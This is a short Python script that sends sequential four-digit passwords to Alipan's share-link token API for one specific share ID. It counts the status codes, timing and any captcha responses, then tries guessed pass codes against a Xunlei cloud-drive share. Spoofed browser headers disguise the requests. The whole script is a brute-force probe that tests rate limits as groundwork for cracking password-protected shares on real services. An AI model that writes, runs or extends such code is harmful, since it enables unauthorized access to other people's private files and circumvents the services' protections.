import requests, time, collections
UA = {"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"}
s = requests.Session(); s.headers.update(UA)
c=collections.Counter(); t0=time.time(); cap=None
for i in range(20):
    r=s.post("https://api.alipan.com/v2/share_link/get_share_token", json={"share_id":"jQ7EJPwYgKF","share_pwd":f"{i:04d}"}, timeout=20,
             headers={"Referer":"https://www.alipan.com/","Origin":"https://www.alipan.com"})
    j=r.json(); c[(r.status_code, j.get("code"))]+=1
    if "验证" in r.text or "captcha" in r.text.lower(): cap=r.text[:120]
print("ALI 20 wrong %.1fs"%(time.time()-t0), dict(c), "captcha:", cap)
# xunlei quick tries
sid="VOSZezeJCYesCKKKrGNJWRhkA1"
for u in [f"https://api-pan.xunlei.com/drive/v1/share?share_id={sid}&pass_code=bhgu&limit=100",
          f"https://api-pan.xunlei.com/drive/v1/share?share_id={sid}&pass_code=0000&limit=100"]:
    try:
        r=s.get(u, timeout=20, headers={"Referer":"https://pan.xunlei.com/","Origin":"https://pan.xunlei.com","x-client-id":"Xxv1"})
        print("XL", r.status_code, r.text[:200].replace("\n"," "))
    except Exception as e: print("XL ERR", e)
